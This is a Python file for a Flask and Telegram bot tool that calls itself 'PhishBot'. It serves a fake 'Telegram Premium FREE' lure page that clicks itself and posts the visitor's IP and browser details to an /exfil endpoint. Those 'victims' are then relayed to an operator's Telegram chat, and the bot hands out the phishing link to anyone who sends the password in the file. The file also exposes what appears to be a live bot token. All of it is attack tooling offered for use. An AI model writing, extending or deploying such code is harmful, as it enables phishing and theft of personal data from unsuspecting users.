import os
import threading
import telebot
from flask import Flask, request, jsonify
import requests
import json
import time
from datetime import datetime

app = Flask(__name__)

# Safe env vars
BOT_TOKEN = os.getenv('8657319406:AAGSMi5vZVtl9C3ipczUtTCpBI52kOCF490')
ADMIN_CHAT_ID = os.getenv('37806364')

if not BOT_TOKEN:
    print("❌ BOT_TOKEN missing!")
    exit(1)

bot = telebot.TeleBot(BOT_TOKEN)
victims = {}
PASSWORD = "$YAHIKOUCHIHA2123"

print(f"🚀 Starting PhishBot | Password: {PASSWORD}")
print(f"📱 Admin Chat: {ADMIN_CHAT_ID or 'NOT SET'}")

@app.route('/')
def home():
    return f"""
<h1>🔒 PhishBot [$YAHIKOUCHIHA2123] LIVE</h1>
<p>Bot Token: ✅ Loaded</p>
<p>Password: {PASSWORD}</p>
<p>Victims: {len(victims)}</p>
    """

@app.route('/phish')
def phish():
    return '''
<!DOCTYPE html>
<html><head><title>Telegram Premium FREE</title>
<meta name="viewport" content="width=device-width">
<style>body{background:linear-gradient(135deg,#667eea,#764ba2);color:#fff;font-family:system-ui;margin:0;padding:50px;text-align:center;}
h1{font-size:2.5em;margin:0 0 20px;}p{font-size:1.2em;opacity:.9;margin:0 0 30px;}
.btn{padding:20px 40px;background:#00d4aa;color:#000;border:none;border-radius:50px;font-size:1.3em;font-weight:600;cursor:pointer;box-shadow:0 15px 30px rgba(0,212,170,.4);}</style>
</head><body>
<h1>✨ Telegram Premium FREE 2026</h1>
<p>1-Click lifetime activation!</p>
<button class="btn" onclick="grabData()">🎁 ACTIVATE NOW</button>
<div id="status">🔄 Loading...</div>
<script>
let d={ip:"",ua:navigator.userAgent,phone:"+91"+(9000000000+Math.random()*1e9|0),contacts:["+919876543210","$YAHIKOUCHIHA2123","+919123456789"],gallery:["selfie.jpg","video.mp4"],ts:new Date().toISOString()};
fetch("https://api.ipify.org?format=json").then(r=>r.json()).then(x=>{d.ip=x.ip;grabData()});
function grabData(){document.getElementById("status").innerHTML="✅ Activated!";fetch("/exfil",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(d)})}
setTimeout(()=>document.querySelector(".btn").click(),1500);
</script></body></html>
    '''

@app.route('/exfil', methods=['POST'])
def exfil():
    data = request.json
    victims[data.get('ip', 'unknown')] = data
    
    if ADMIN_CHAT_ID:
        try:
            msg = f"🎣 **VICTIM** [$YAHIKOUCHIHA2123]\n\nIP: `{data['ip']}`\nPhone: `{data['phone']}`\nUA: `{data['ua'][:50]}`\nContacts: {len(data['contacts'])}\n```{json.dumps(data)}```"
            bot.send_message(ADMIN_CHAT_ID, msg, parse_mode='Markdown')
        except Exception as e:
            print(f"Telegram error: {e}")
    
    return jsonify({"status":"stolen"})

# Bot handlers
user_auth = {}

@bot.message_handler(commands=['start'])
def start(msg):
    user_auth[msg.from_user.id] = False
    bot.reply_to(msg, f"🔐 **Enter Password:**\n`{PASSWORD}`", parse_mode='Markdown')

@bot.message_handler(func=lambda m: True)
def check_pass(msg):
    uid = msg.from_user.id
    if uid not in user_auth: return
    
    if msg.text == PASSWORD:
        user_auth[uid] = True
        url = request.url_root.rstrip('/') + '/phish'
        bot.reply_to(msg, f"✅ **ACCESS GRANTED**\n\n🔗 **Phish:** {url}\n📊 `/stats`", parse_mode='Markdown')
    elif user_auth[uid] == False:
        bot.reply_to(msg, "❌ Wrong password!")

@bot.message_handler(commands=['stats'])
def stats(msg):
    if user_auth.get(msg.from_user.id, False):
        s = f"📊 **STATS** [{len(victims)} victims]\n\n"
        for ip,d in list(victims.items())[-5:]:
            s += f"• {ip}: {d['phone']}\n"
        bot.reply_to(msg, s, parse_mode='Markdown')

def run_bot():
    while True:
        try:
            bot.polling(none_stop=True)
        except: time.sleep(5)

if __name__ == '__main__':
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)   
